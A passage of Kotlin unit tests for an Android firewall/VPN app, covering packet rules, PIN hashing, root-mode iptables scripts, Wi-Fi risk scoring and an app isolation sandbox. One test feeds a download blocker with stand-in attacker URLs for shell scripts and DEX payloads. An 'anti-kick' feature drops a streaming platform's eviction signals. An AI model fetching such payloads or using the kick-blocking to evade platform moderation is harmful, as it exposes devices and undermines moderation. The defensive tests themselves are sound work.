        assertTrue(jsonOut.contains("blockOtherVpnsGlobal"))
        assertTrue(jsonOut.contains("vpnOnlySelectedAppsMode"))
        assertTrue(jsonOut.contains("perAppKillSwitch"))
        assertTrue(jsonOut.contains("ads.example.com"))
        assertTrue(jsonOut.contains("tracker.example.org"))

        // Secret keys AND secret values are COMPLETELY excluded
        for (forbidden in com.example.data.repository.FirewallRepository.EXCLUDED_SECRET_KEYS) {
            assertFalse("Forbidden key leaked into 2-key payload: $forbidden", jsonOut.contains("\"$forbidden\""))
        }
        for (secretValue in listOf(
            "SUPER_SECRET_PIN_SALT_99",
            "SUPER_SECRET_PIN_HASH_88",
            "SUPER_SECRET_PAT_SALT_77",
            "SUPER_SECRET_PAT_HASH_66",
            "MY_PRIVATE_PROXY_USER",
            "MY_PRIVATE_PROXY_PASSWORD",
            "SecretDir"
        )) {
            assertFalse("Secret value leaked into 2-key payload: $secretValue", jsonOut.contains(secretValue))
        }
    }

    @Test
    fun v14_antiKick_antiBlock_separate_securityGuard_rootMode_and_audit() {
        val evaluator = RuleEvaluator()
        val baseRule = AppRuleEntity(
            packageName = "com.example.liveapp",
            uid = 11300,
            appName = "Live Stream Test",
            isSystemApp = false,
            isLivestreamSafe = true,
            streamHoldEnabled = true,
            streamBlockServerCutSignals = false,
            streamDisablePinLockTrigger = false,
            bypassLockdown = true
        )
        val fgWifi = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = baseRule.packageName
        )
        val basePrefs = FirewallPreferences(
            livestreamAntiCutEnabled = true,
            streamHoldPreserveMediaOnKillSwitch = true,
            autoIntelligentMode = com.example.data.model.AutoIntelligentMode.MANUAL
        )
        val baseTcp = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "203.0.113.42",
            sourcePort = 51000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 80, totalLength = 120
        )

        // 1. Anti-Kick ON, Anti-Block OFF -> blocks kick/evict side-channels, allows pin-lock host
        val antiKickOnly = baseRule.copy(antiKickEnabled = true, antiBlockEnabled = false)
        val kickEval = evaluator.evaluatePacket(
            uid = antiKickOnly.uid,
            rule = antiKickOnly,
            packet = baseTcp.copy(tlsSniDomain = "kick-user.example.tv"),
            prefs = basePrefs,
            net = fgWifi,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.STREAM_CUT_BLOCKED, kickEval.decision)
        assertEquals("ANTI_KICK_BLOCKED", kickEval.threatCategory)

        val pinWhileKickOnly = evaluator.evaluatePacket(
            uid = antiKickOnly.uid,
            rule = antiKickOnly,
            packet = baseTcp.copy(tlsSniDomain = "verify-pin.example.tv"),
            prefs = basePrefs,
            net = fgWifi,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, pinWhileKickOnly.decision)

        // 2. Anti-Kick OFF, Anti-Block ON -> blocks pin-lock/overlay side-channels, allows kick host
        val antiBlockOnly = baseRule.copy(antiKickEnabled = false, antiBlockEnabled = true)
        val blockEval = evaluator.evaluatePacket(
            uid = antiBlockOnly.uid,
            rule = antiBlockOnly,
            packet = baseTcp.copy(tlsSniDomain = "verify-pin.example.tv"),
            prefs = basePrefs,
            net = fgWifi,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.STREAM_CUT_BLOCKED, blockEval.decision)
        assertEquals("ANTI_BLOCK_TRIGGERED", blockEval.threatCategory)

        val kickWhileBlockOnly = evaluator.evaluatePacket(
            uid = antiBlockOnly.uid,
            rule = antiBlockOnly,
            packet = baseTcp.copy(tlsSniDomain = "kick-user.example.tv"),
            prefs = basePrefs,
            net = fgWifi,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, kickWhileBlockOnly.decision)

        // 3. Intelligent Background Security Guard catches turning OFF protective switches & fixes them
        val hardened = FirewallPreferences(
            preventAutoDisconnect = true,
            ipv6LeakProtection = true,
            dohEnabled = true,
            blockHomographPhishingDns = true,
            adBlockerGlobalEnabled = true,
            blockBackgroundTrackersGlobal = true,
            ddosProtectionEnabled = true,
            antiTapjackingEnabled = true,
            antiKeyloggerEnabled = true,
            blockStunWebRtcLeaks = true,
            block2gDowngradeGlobal = true,
            autoBlockBgTrackersWithStrictMode = true,
            dnsRebindingGuardEnabled = true,
            blockDangerousPorts = true,
            allowPlaintextDnsFallback = false
        )
        val weakenedDoh = hardened.copy(dohEnabled = false)
        val dohRisk = com.example.vpn.SecurityImpactGuard.detectNewlyIntroducedRisk(hardened, weakenedDoh)
        assertNotNull(dohRisk)
        val fixedDoh = com.example.vpn.SecurityImpactGuard.applyFix(weakenedDoh, dohRisk!!.fixAction)
        assertTrue(fixedDoh.dohEnabled)

        val weakenedIpv6 = hardened.copy(ipv6LeakProtection = false)
        val ipv6Risk = com.example.vpn.SecurityImpactGuard.detectNewlyIntroducedRisk(hardened, weakenedIpv6)
        assertNotNull(ipv6Risk)
        assertTrue(com.example.vpn.SecurityImpactGuard.applyFix(weakenedIpv6, ipv6Risk!!.fixAction).ipv6LeakProtection)

        val weakenedAds = hardened.copy(adBlockerGlobalEnabled = false)
        val adsRisk = com.example.vpn.SecurityImpactGuard.detectNewlyIntroducedRisk(hardened, weakenedAds)
        assertNotNull(adsRisk)
        assertTrue(com.example.vpn.SecurityImpactGuard.applyFix(weakenedAds, adsRisk!!.fixAction).adBlockerGlobalEnabled)

        // 4. Unbiased Total Audit Report produces honest score <= 100, competitor comparisons & OS limits
        val auditReport = com.example.vpn.SecurityImpactGuard.computeTotalAuditReport(
            prefs = hardened,
            rules = listOf(antiKickOnly),
            isSuAvailable = false
        )
        assertTrue(auditReport.totalScore in 50..96) // Never falsely inflates non-root to 100/100
        assertEquals(8, auditReport.categories.size)
        assertTrue(auditReport.comparisons.size >= 5)
        assertTrue(auditReport.osLimitations.size >= 3)

        // 5. DeviceModeOptimizer toggles Non-Root VPN <-> Root Hybrid cleanly & emits iptables script
        val rootPrefs = com.example.vpn.DeviceModeOptimizer.applyMode(
            hardened,
            com.example.data.model.DeviceRootMode.ROOT_HYBRID
        )
        assertEquals(com.example.data.model.DeviceRootMode.ROOT_HYBRID, rootPrefs.deviceRootMode)
        assertEquals(com.example.data.model.EngineMode.ROOT_IPTABLES, rootPrefs.engineMode)

        val nonRootPrefs = com.example.vpn.DeviceModeOptimizer.applyMode(
            rootPrefs,
            com.example.data.model.DeviceRootMode.NON_ROOT_VPN
        )
        assertEquals(com.example.data.model.DeviceRootMode.NON_ROOT_VPN, nonRootPrefs.deviceRootMode)
        assertEquals(com.example.data.model.EngineMode.HYBRID_TUN, nonRootPrefs.engineMode)

        val script = com.example.vpn.DeviceModeOptimizer.buildRootScript(
            blockedPackagesWithUids = listOf("com.example.liveapp" to 11300),
            strictAntiDisconnect = true
        )
        assertTrue(script.contains("iptables"))
        assertTrue(script.contains("11300"))

        // 6. Snapshot / 2-key payload includes v14 fields and excludes all Vault secret keys
        val jsonOut = com.example.data.repository.FirewallRepository.buildNonSensitiveSettingsPayloadJson(
            prefs = rootPrefs,
            rules = listOf(antiKickOnly),
            endpoints = emptyList(),
            customDns = emptyList()
        )
        assertTrue(jsonOut.contains("antiKickEnabled"))
        assertTrue(jsonOut.contains("antiBlockEnabled"))
        assertTrue(jsonOut.contains("deviceRootMode"))
        assertTrue(jsonOut.contains("ROOT_HYBRID"))
        for (forbidden in com.example.data.repository.FirewallRepository.EXCLUDED_SECRET_KEYS) {
            assertFalse("Forbidden key leaked into v14 payload: $forbidden", jsonOut.contains("\"$forbidden\""))
        }
    }

    @Test
    fun v15_selfIntegrity_pbkdf2_constantTime_and_legacyCompat() {
        val salt = "0123456789abcdef0123456789abcdef"
        val pin = "482916"
        val derived = com.example.vpn.SelfIntegrityShield.deriveSecretHashPbkdf2(salt, pin)

        assertTrue(derived.startsWith(com.example.vpn.SelfIntegrityShield.PBKDF2_PREFIX))
        assertTrue(com.example.vpn.SelfIntegrityShield.verifySecretConstantTime(salt, pin, derived))
        assertFalse(com.example.vpn.SelfIntegrityShield.verifySecretConstantTime(salt, "482917", derived))
        assertFalse(com.example.vpn.SelfIntegrityShield.verifySecretConstantTime("wrong_salt", pin, derived))
        assertFalse(com.example.vpn.SelfIntegrityShield.verifySecretConstantTime(salt, pin, ""))

        // Verify legacy single-pass SHA-256 hashes still unlock smoothly without locking out existing users
        val legacyHash = java.security.MessageDigest.getInstance("SHA-256")
            .digest("$salt:$pin".toByteArray(Charsets.UTF_8))
            .joinToString("") { "%02x".format(it) }
        assertTrue(com.example.vpn.SelfIntegrityShield.verifySecretConstantTime(salt, pin, legacyHash))
        assertFalse(com.example.vpn.SelfIntegrityShield.verifySecretConstantTime(salt, "000000", legacyHash))
    }

    @Test
    fun v16_rootAutoDetect_rollback_and_wifiSecurityGuard() {
        // 1. Root / Non-Root target mode mapping & auto-tuning
        val nonRoot = com.example.vpn.RootDetectionResult(
            isRooted = false,
            detectedIndicators = emptyList(),
            modeLabel = "NON-ROOTED MODE"
        )
        val rooted = com.example.vpn.RootDetectionResult(
            isRooted = true,
            detectedIndicators = listOf("Found: /system/bin/su"),
            modeLabel = "ROOTED MODE"
        )
        assertEquals(
            com.example.data.model.DeviceRootMode.NON_ROOT_VPN,
            com.example.vpn.DeviceModeOptimizer.targetModeForDetection(nonRoot)
        )
        assertEquals(
            com.example.data.model.DeviceRootMode.ROOT_HYBRID,
            com.example.vpn.DeviceModeOptimizer.targetModeForDetection(rooted)
        )

        val tunedNonRoot = com.example.vpn.DeviceModeOptimizer.applyMode(
            FirewallPreferences(allowPlaintextDnsFallback = true, blockDnsBypassPorts = false),
            com.example.data.model.DeviceRootMode.NON_ROOT_VPN
        )
        assertEquals(com.example.data.model.EngineMode.HYBRID_TUN, tunedNonRoot.engineMode)
        assertFalse(tunedNonRoot.allowPlaintextDnsFallback)
        assertTrue(tunedNonRoot.blockDnsBypassPorts)
        assertTrue(tunedNonRoot.blockDangerousPorts)

        val tunedRoot = com.example.vpn.DeviceModeOptimizer.applyMode(
            tunedNonRoot,
            com.example.data.model.DeviceRootMode.ROOT_HYBRID
        )
        assertEquals(com.example.data.model.EngineMode.ROOT_IPTABLES, tunedRoot.engineMode)
        assertTrue(tunedRoot.blockQuicUdp443)
        assertTrue(tunedRoot.dnsRebindingGuardEnabled)

        val rollback = com.example.vpn.DeviceModeOptimizer.buildRollbackScript()
        assertTrue(rollback.contains("NETFVP_OUT"))
        assertTrue(rollback.contains("-X NETFVP_OUT"))

        // 2. Wi-Fi standard classification
        val abg = com.example.vpn.WifiSecurityGuard.classifyWifiStandard(1)
        val wifi4 = com.example.vpn.WifiSecurityGuard.classifyWifiStandard(4)
        val wifi6 = com.example.vpn.WifiSecurityGuard.classifyWifiStandard(6)
        val wifi7 = com.example.vpn.WifiSecurityGuard.classifyWifiStandard(8)
        assertEquals("802.11a/b/g", abg.shortLabel)
        assertTrue(abg.isLegacy)
        assertEquals("Wi-Fi 4", wifi4.shortLabel)
        assertTrue(wifi4.isLegacy)
        assertEquals("Wi-Fi 6/6E", wifi6.shortLabel)
        assertFalse(wifi6.isLegacy)
        assertEquals("Wi-Fi 7", wifi7.shortLabel)
        assertFalse(wifi7.isLegacy)

        // 3. Wi-Fi risk & CVE evaluation
        val openReport = com.example.vpn.WifiSecurityGuard.evaluateWifiRisk(
            isConnectedToWifi = true,
            standardInfo = abg,
            encryptionLabel = "Open (No Encryption)",
            securityLevel = com.example.vpn.WifiSecurityLevel.CRITICAL,
            isCaptivePortal = true
        )
        assertEquals(com.example.vpn.WifiSecurityLevel.CRITICAL, openReport.securityLevel)
        assertTrue(openReport.safetyScore < 30)
        assertTrue(openReport.vulnerabilities.any { it.id == "legacy_abg" })
        assertTrue(openReport.vulnerabilities.any { it.id == "captive_portal_mitm" })

        val tkipReport = com.example.vpn.WifiSecurityGuard.evaluateWifiRisk(
            isConnectedToWifi = true,
            standardInfo = wifi4,
            encryptionLabel = "WPA/WPA2 Legacy (TKIP)",
            securityLevel = com.example.vpn.WifiSecurityLevel.HIGH
        )
        assertEquals(com.example.vpn.WifiSecurityLevel.HIGH, tkipReport.securityLevel)

        val wpa2Report = com.example.vpn.WifiSecurityGuard.evaluateWifiRisk(
            isConnectedToWifi = true,
            standardInfo = wifi6,
            encryptionLabel = "WPA2-PSK (AES-CCMP)",
            securityLevel = com.example.vpn.WifiSecurityLevel.MEDIUM
        )
        assertTrue(wpa2Report.vulnerabilities.any { it.cveOrRef.contains("KRACK") })

        val transitionReport = com.example.vpn.WifiSecurityGuard.evaluateWifiRisk(
            isConnectedToWifi = true,
            standardInfo = wifi6,
            encryptionLabel = "WPA2/WPA3 Transition",
            securityLevel = com.example.vpn.WifiSecurityLevel.MEDIUM
        )
        assertTrue(transitionReport.vulnerabilities.any { it.cveOrRef.contains("Dragonblood") })

        val wpa3Report = com.example.vpn.WifiSecurityGuard.evaluateWifiRisk(
            isConnectedToWifi = true,
            standardInfo = wifi6,
            encryptionLabel = "WPA3-SAE (Modern)",
            securityLevel = com.example.vpn.WifiSecurityLevel.SAFE,
            frequencyMhz = 5180,
            linkSpeedMbps = 1200
        )
        assertEquals(com.example.vpn.WifiSecurityLevel.SAFE, wpa3Report.securityLevel)
        assertTrue(wpa3Report.safetyScore >= 95)

        // 4. 1-Tap Wi-Fi Guard Hardening preset
        val hardenedWifi = com.example.vpn.WifiSecurityGuard.applyWifiHardening(
            FirewallPreferences(
                dohEnabled = false,
                allowPlaintextDnsFallback = true,
                ipv6LeakProtection = false,
                dnsRebindingGuardEnabled = false,
                blockNearbyLanGlobal = false,
                blockPlaintextHttp = false,
                blockDangerousPorts = false,
                blockStunWebRtcLeaks = false,
                blockHomographPhishingDns = false
            )
        )
        assertTrue(hardenedWifi.dohEnabled)
        assertFalse(hardenedWifi.allowPlaintextDnsFallback)
        assertTrue(hardenedWifi.ipv6LeakProtection)
        assertTrue(hardenedWifi.dnsRebindingGuardEnabled)
        assertTrue(hardenedWifi.blockNearbyLanGlobal)
        assertTrue(hardenedWifi.blockPlaintextHttp)
        assertTrue(hardenedWifi.blockDangerousPorts)
        assertTrue(hardenedWifi.blockStunWebRtcLeaks)
        assertTrue(hardenedWifi.blockHomographPhishingDns)
    }

    @Test
    fun v17_systemAuditLab_rootChecker_and_zeroGoogleReport() {
        // 1. APK flag posture (read-only audit, never patches third-party APKs)
        val debugFindings = com.example.tools.SystemAuditLabEngine.evaluateApkPosture(
            packageName = "com.example.sideloaded",
            appName = "Sketchy App",
            isSystemApp = false,
            isSideloaded = true,
            isDebuggable = true,
            usesCleartextTraffic = true,
            allowBackup = true,
            targetSdk = 28,
            isNetworkBlocked = false,
            isAppLocked = false,
            deviceSdk = 35
        )
        assertTrue(debugFindings.any { it.id == "apk_debuggable_com.example.sideloaded" && it.severity == com.example.tools.AuditLabSeverity.CRITICAL && it.isAutoSafeFixable })
        assertTrue(debugFindings.any { it.id == "apk_cleartext_com.example.sideloaded" })
        assertTrue(debugFindings.any { it.id == "apk_backup_com.example.sideloaded" })
        assertTrue(debugFindings.any { it.id == "apk_old_sdk_com.example.sideloaded" })

        val cleanFindings = com.example.tools.SystemAuditLabEngine.evaluateApkPosture(
            packageName = "com.example.clean",
            appName = "Clean App",
            isSystemApp = false,
            isSideloaded = false,
            isDebuggable = false,
            usesCleartextTraffic = false,
            allowBackup = false,
            targetSdk = 35,
            isNetworkBlocked = false,
            isAppLocked = false,
            deviceSdk = 35
        )
        assertTrue(cleanFindings.isEmpty())

        // 2. Shared storage artifact detection
        val secretArt = com.example.tools.SystemAuditLabEngine.classifyStorageArtifact("server_key.pem", 2048L, "Download")
        assertNotNull(secretArt)
        assertEquals(com.example.tools.AuditLabSeverity.HIGH, secretArt!!.severity)

        val apkArt = com.example.tools.SystemAuditLabEngine.classifyStorageArtifact("old.apk", 5_000_000L, "Download")
        assertNotNull(apkArt)
        assertEquals(com.example.tools.AuditLabSeverity.MEDIUM, apkArt!!.severity)

        val binArt = com.example.tools.SystemAuditLabEngine.classifyStorageArtifact("payload.dex", 12_000L, "Download")
        assertNotNull(binArt)
        assertEquals(com.example.tools.AuditLabSeverity.HIGH, binArt!!.severity)

        org.junit.Assert.assertNull(com.example.tools.SystemAuditLabEngine.classifyStorageArtifact("family_photo.jpg", 300_000L, "Pictures"))

        // 3. Honest unbiased audit score (never falsely inflates non-root to 100/100)
        val nonRootReport = com.example.tools.DetailedRootReport(isRooted = false, modeLabel = "NON-ROOTED MODE")
        val (cleanNonRootScore, _) = com.example.tools.SystemAuditLabEngine.computeUnbiasedAuditScore(
            rootReport = nonRootReport,
            debuggableUserApps = 0,
            cleartextUserApps = 0,
            storageHighRiskCount = 0,
            storageFoldersGranted = 1
        )
        assertTrue(cleanNonRootScore in 85..93)

        val (riskyScore, _) = com.example.tools.SystemAuditLabEngine.computeUnbiasedAuditScore(
            rootReport = nonRootReport,
            debuggableUserApps = 2,
            cleartextUserApps = 3,
            storageHighRiskCount = 2,
            storageFoldersGranted = 1
        )
        assertTrue(riskyScore < cleanNonRootScore)

        // 4. Competitor comparisons & sanitized export (zero Google/Vault secrets)
        val comps = com.example.tools.SystemAuditLabEngine.buildCompetitorComparisons()
        assertTrue(comps.size >= 4)
        val md = com.example.tools.SystemAuditLabEngine.buildSanitizedMarkdownReport(
            rootReport = nonRootReport,
            totalApps = 50,
            debuggableCount = 1,
            cleartextCount = 2,
            backupCount = 1,
            oldSdkCount = 3,
            storageArtifacts = 1,
            score = riskyScore,
            findings = debugFindings
        )
        assertTrue(md.contains("NON-ROOTED MODE"))
        assertTrue(md.contains("0 Google/Firebase SDKs"))
        assertFalse(md.contains("pinHash"))
        assertFalse(md.contains("vaultPatternHash"))
    }

    @Test
    fun v18_isolationBox_ruleHold_sha256_and_webPrivacy() {
        val evaluator = RuleEvaluator()
        val isolatedPkg = "com.example.iso.hold"
        val ruleBypass = AppRuleEntity(
            packageName = isolatedPkg,
            uid = 11500,
            appName = "IsoHoldTest",
            isSystemApp = false,
            applyRules = false,
            routeThroughVpn = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true
        )
        val fgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = isolatedPkg
        )

        try {
            // 1. Restart/reload safety: sessionActive=true persists isolation even if in-memory isRunning=false
            IsolationBoxRuntime.setSessionForTesting(isRunning = false, packages = emptySet())
            assertTrue(
                IsolationBoxRuntime.isEffectivelyIsolated(
                    packageName = isolatedPkg,
                    isolatedPackages = setOf(isolatedPkg),
                    sessionActive = true
                )
            )
            assertFalse(
                IsolationBoxRuntime.isEffectivelyIsolated(
                    packageName = isolatedPkg,
                    isolatedPackages = setOf(isolatedPkg),
                    sessionActive = false
                )
            )

            // 2. Blocks external plaintext DNS (port 53 to 8.8.8.8) & HTTP 80, allows local TUN DNS & HTTPS 443
            val isoPrefs = FirewallPreferences(
                isolatedPackages = setOf(isolatedPkg),
                isolationSessionActive = true,
                isolationBlockCleartextQuicStun = true,
                isolationBlockBgAndLan = true,
                isolationAirGapOffline = false
            )
            val externalDns = ParsedPacket(
                ipVersion = 4, protocolNumber = 17, protocolName = "UDP",
                sourceIp = "10.215.173.1", destIp = "8.8.8.8",
                sourcePort = 52000, destPort = 53,
                headerLength = 20, payloadOffset = 28, payloadLength = 32, totalLength = 60
            )
            val localTunDns = externalDns.copy(destIp = "10.215.173.2")
            val http80 = externalDns.copy(protocolNumber = 6, protocolName = "TCP", destIp = "93.184.216.34", destPort = 80)
            val https443 = http80.copy(destPort = 443, tlsSniDomain = "example.com")

            val extDnsEval = evaluator.evaluatePacket(
                uid = 11500, rule = ruleBypass, packet = externalDns, prefs = isoPrefs,
                net = fgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ISOLATION_BLOCKED, extDnsEval.decision)

            val tunDnsEval = evaluator.evaluatePacket(
                uid = 11500, rule = ruleBypass, packet = localTunDns, prefs = isoPrefs,
                net = fgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ALLOWED, tunDnsEval.decision)

            val httpEval = evaluator.evaluatePacket(
                uid = 11500, rule = ruleBypass, packet = http80, prefs = isoPrefs,
                net = fgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ISOLATION_BLOCKED, httpEval.decision)

            val httpsEval = evaluator.evaluatePacket(
                uid = 11500, rule = ruleBypass, packet = https443, prefs = isoPrefs,
                net = fgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.ALLOWED, httpsEval.decision)
        } finally {
            IsolationBoxRuntime.setSessionForTesting(isRunning = false, packages = emptySet())
        }

        // 3. Deterministic SHA-256 policy snapshot fingerprint (64 uppercase hex chars)
        val hashA = IsolationBoxRuntime.computePolicyIntegritySha256(
            isolatedPackages = setOf("com.a", "com.b"),
            blockBgAndLan = true,
            stripAds = true,
            blockCleartextQuicStun = true,
            blockIpLocation = true,
            airGap = false,
            forceProxy = false,
            wipeClipboard = true
        )
        val hashAReordered = IsolationBoxRuntime.computePolicyIntegritySha256(
            isolatedPackages = setOf("com.b", "com.a"),
            blockBgAndLan = true,
            stripAds = true,
            blockCleartextQuicStun = true,
            blockIpLocation = true,
            airGap = false,
            forceProxy = false,
            wipeClipboard = true
        )
        val hashB = IsolationBoxRuntime.computePolicyIntegritySha256(
            isolatedPackages = setOf("com.a", "com.b"),
            blockBgAndLan = false,
            stripAds = true,
            blockCleartextQuicStun = true,
            blockIpLocation = true,
            airGap = false,
            forceProxy = false,
            wipeClipboard = true
        )
        assertEquals(64, hashA.length)
        assertEquals(hashA, hashAReordered)
        assertTrue(hashA != hashB)

        // 4. Web Sandbox HTTPS auto-upgrade, tracking param stripper & executable download blocker
        assertEquals("https://example.org/page", IsolationBoxRuntime.upgradeHttpToHttps("http://example.org/page"))
        assertEquals("http://localhost:8080/test", IsolationBoxRuntime.upgradeHttpToHttps("http://localhost:8080/test"))
        assertEquals("http://192.168.1.1/status", IsolationBoxRuntime.upgradeHttpToHttps("http://192.168.1.1/status"))
        assertEquals(
            "https://news.example/article?id=42#top",
            IsolationBoxRuntime.stripTrackingParams("https://news.example/article?utm_source=social&id=42&fbclid=xyz&gclid=123#top")
        )
        assertTrue(IsolationBoxRuntime.isBlockedDownloadUrl("https://evil.test/app.apk?token=1"))
        assertTrue(IsolationBoxRuntime.isBlockedDownloadUrl("https://evil.test/drop.sh"))
        assertTrue(IsolationBoxRuntime.isBlockedDownloadUrl("https://evil.test/payload.dex"))
        assertFalse(IsolationBoxRuntime.isBlockedDownloadUrl("https://docs.example/manual.pdf"))

        // 5. Offline Auto-Guard Intelligence flags missing rule hold and hardens safely (no offline lockout)
        val weakPrefs = FirewallPreferences(
            isolatedPackages = setOf(isolatedPkg),
            isolationSessionActive = false,
            isolationBlockCleartextQuicStun = false,
            isolationBlockBgAndLan = false,
            isolationAirGapOffline = false
        )
        val report = com.example.vpn.SecurityImpactGuard.evaluateIsolationAdvisor(weakPrefs, listOf(ruleBypass))
        assertTrue(report.needsHardening)
        assertEquals(1, report.appsMissingRuleHold)
        val hardened = com.example.vpn.SecurityImpactGuard.hardenIsolationPrefs(weakPrefs)
        assertTrue(hardened.isolationBlockCleartextQuicStun)
        assertTrue(hardened.isolationBlockBgAndLan)
        assertTrue(hardened.isolationStripAdsTrackers)
        assertTrue(hardened.dohEnabled)
        assertFalse(hardened.isolationAirGapOffline)
    }

    @Test
    fun v19_networkOnlyModes_threePrecedences_and_pushIpBlocking() {
        val evaluator = RuleEvaluator()
        val pkg = "com.example.chat"
        val defaultPrefs = FirewallPreferences()
        assertTrue(defaultPrefs.isSimpleUiMode) // Pro Mode OFF by default

        val baseRule = AppRuleEntity(
            packageName = pkg,
            uid = 12001,
            appName = "Chat App",
            isSystemApp = false,
            allowWifi = true,
            allowSim1 = true,
            allowSim2 = false,
            allowOtherNetwork = true,
            allowForeground = true,
            allowBackground = false,
            bypassLockdown = true,
            lockdownAllowForeground = true,
            lockdownAllowBackground = false,
            lockdownEssentialOnly = true,
            blockPushBackground = true,
            blockOverlayTriggers = true,
            blockAutoUpdateEndpoints = true,
            blockTelemetryFingerprinting = true,
            followGlobalMode = true
        )

        val wifiFg = ActiveNetworkState(transport = ActiveTransport.WIFI, isScreenOn = true, foregroundPackage = pkg)
        val sim1Fg = ActiveNetworkState(transport = ActiveTransport.CELLULAR, simSlot = SimSlot.SIM_1, isScreenOn = true, foregroundPackage = pkg)
        val sim2Fg = ActiveNetworkState(transport = ActiveTransport.CELLULAR, simSlot = SimSlot.SIM_2, isScreenOn = true, foregroundPackage = pkg)
        val ethFg = ActiveNetworkState(transport = ActiveTransport.ETHERNET, isScreenOn = true, foregroundPackage = pkg)
        val wifiBg = wifiFg.copy(foregroundPackage = "com.other.home")

        // 1. All 7 NetworkOnlyModes behave accurately
        val wifiOnlyPrefs = FirewallPreferences(networkOnlyMode = com.example.data.model.NetworkOnlyMode.WIFI_ONLY)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, wifiOnlyPrefs, wifiFg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, wifiOnlyPrefs, sim1Fg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, wifiOnlyPrefs, ethFg).first)

        val sim1OnlyPrefs = FirewallPreferences(networkOnlyMode = com.example.data.model.NetworkOnlyMode.SIM1_ONLY)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, sim1OnlyPrefs, sim1Fg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, sim1OnlyPrefs, wifiFg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, sim1OnlyPrefs, sim2Fg).first)

        val sim2OnlyPrefs = FirewallPreferences(
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.SIM2_ONLY,
            globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.GLOBAL_OVERRIDE
        )
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, sim2OnlyPrefs, sim2Fg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, sim2OnlyPrefs, sim1Fg).first)

        val mobileOnlyPrefs = FirewallPreferences(networkOnlyMode = com.example.data.model.NetworkOnlyMode.MOBILE_ONLY)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, mobileOnlyPrefs, sim1Fg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, mobileOnlyPrefs, wifiFg).first)

        val otherOnlyPrefs = FirewallPreferences(networkOnlyMode = com.example.data.model.NetworkOnlyMode.OTHER_ONLY)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, otherOnlyPrefs, ethFg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, otherOnlyPrefs, wifiFg).first)

        // 2. All 3 GlobalRulePrecedence modes
        // RESPECT_APP_RULES: SIM 2 allowed by MOBILE_ONLY globally, still blocked by app's allowSim2=false
        val respectPrefs = FirewallPreferences(
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.MOBILE_ONLY,
            globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.RESPECT_APP_RULES
        )
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, respectPrefs, sim2Fg).first)

        // GLOBAL_OVERRIDE: SIM 2 allowed because MOBILE_ONLY strictly overrides allowSim2=false
        val overridePrefs = respectPrefs.copy(globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.GLOBAL_OVERRIDE)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, overridePrefs, sim2Fg).first)

        // PER_APP_CHOICE: App with followGlobalMode=false ignores WIFI_ONLY on SIM 1
        val perAppPrefs = FirewallPreferences(
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.WIFI_ONLY,
            globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.PER_APP_CHOICE
        )
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, perAppPrefs, sim1Fg).first)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule.copy(followGlobalMode = false), perAppPrefs, sim1Fg).first)

        // 3. Lockdown with applied rules (FG allowed, BG blocked, Overlay/Updates/Fingerprint still blocked)
        val lockdownPrefs = FirewallPreferences(
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.LOCKDOWN,
            isLockdownMode = true,
            globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.RESPECT_APP_RULES
        )
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, lockdownPrefs, wifiFg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule, lockdownPrefs, wifiBg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule.copy(bypassLockdown = false), lockdownPrefs, wifiFg).first)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(baseRule.copy(allowWifi = false), lockdownPrefs, wifiFg).first)

        val updatePkt = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 51000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 30, totalLength = 70,
            tlsSniDomain = "ota.updates.vendor.example"
        )
        val updateEval = evaluator.evaluatePacket(
